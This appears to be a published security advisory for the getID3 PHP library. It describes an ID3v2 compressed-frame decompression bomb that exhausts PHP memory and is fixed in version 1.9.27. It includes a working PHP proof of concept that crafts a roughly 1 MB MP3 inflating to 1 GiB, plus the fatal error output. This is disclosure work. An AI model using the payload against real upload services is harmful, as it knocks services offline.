---
title: Compressed ID3v2 frames are decompressed without a size limit (decompression bomb)
summary: A roughly 1 MB audio file with one compressed ID3v2 frame inflates to gigabytes when getID3 analyses it, killing the PHP worker with a fatal out-of-memory error.
ghsa: GHSA-c2xw-vp6w-gpph
repo: JamesHeinrich/getID3
severity: medium
cwes: [CWE-409]
ecosystem: packagist
packages:
  - { name: james-heinrich/getid3, affected: '<= 1.9.26' }
fixes:
  - https://github.com/JamesHeinrich/getID3/commit/2ce1c4b2ff105d62af90b807b71086fcaa889821
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: NotAFlightRisk, role: remediation_developer }
  - { login: JamesHeinrich, role: coordinator }
timeline:
  - { date: 2026-09-22, event: reported }
  - { date: 2026-09-22, event: patched }
  - { date: 2026-09-22, event: released, note: 1.9.27 }
  - { date: 2026-09-22, event: published }
links:
  - { label: 1.9.27 release notes, url: 'https://github.com/JamesHeinrich/getID3/releases/tag/v1.9.27' }
---

## Summary

`getid3_id3v2::ParseID3v2Frame()` decompresses any ID3v2 frame carrying the compression flag by calling `gzuncompress()` with no output-size limit. A small file can declare a frame whose zlib payload inflates to an arbitrary size, so a ~1 MB upload forces a multi-gigabyte allocation and exhausts memory. ID3v2 parsing is on by default (`option_tag_id3v2`), so any file handed to `analyze()` reaches this path.

## Proof of concept

Reproduced on a clean install of getID3 1.9.26 (PHP 8.3, `memory_limit = 128M`).

```php
<?php
require 'getid3/getid3.php';

// One ID3v2.3 frame flagged compressed, whose zlib payload inflates to 1 GiB of zeros.
$def  = deflate_init(ZLIB_ENCODING_DEFLATE, ['level' => 9]);
$zlib = '';
for ($i = 0; $i < 1024; $i++) {                 // 1024 x 1 MiB = 1 GiB
    $zlib .= deflate_add($def, str_repeat("\x00", 1048576), ZLIB_NO_FLUSH);
}
$zlib .= deflate_add($def, '', ZLIB_FINISH);    // ~1 MB compressed

$body  = pack('N', 1073741824) . $zlib;          // [declared size][zlib stream]
$frame = 'TALB' . pack('N', strlen($body)) . "\x00\x80" . $body; // 0x0080 = compression flag
$n     = strlen($frame);
$sync  = chr(($n>>21)&0x7f).chr(($n>>14)&0x7f).chr(($n>>7)&0x7f).chr($n&0x7f);
file_put_contents('bomb.mp3', 'ID3'."\x03\x00\x00".$sync.$frame);  // ~1 MB file

(new getID3())->analyze('bomb.mp3');
```

Result:

```
Fatal error: Allowed memory size of 134217728 bytes exhausted
(tried to allocate 72451182 bytes) in .../module.tag.id3v2.php on line 625
```

It's a fatal, not a catchable exception. The `@` on `gzuncompress` only hides the warning, and getID3's own read guard (`getid3_handler::fread`) never sees it because the oversized allocation happens inside zlib. The four-byte "decompressed size" the frame declares is read at line 621 but never used to cap anything.

## Impact

An attacker who gets an app to call `analyze()` on an uploaded file (a common use for getID3) can kill the PHP worker with one small request, at roughly 1000:1 amplification. Repeat it and workers keep dying, so the service goes down. No auth, no non-default option, no user interaction beyond the upload.

It's availability only, and it needs the app to run getID3 over attacker-supplied files. The fix is to pass `gzuncompress()` a `max_length` bounded by a fixed sane cap (not the frame's own declared size, which the attacker controls), and to skip decompression when the declared size is implausible.
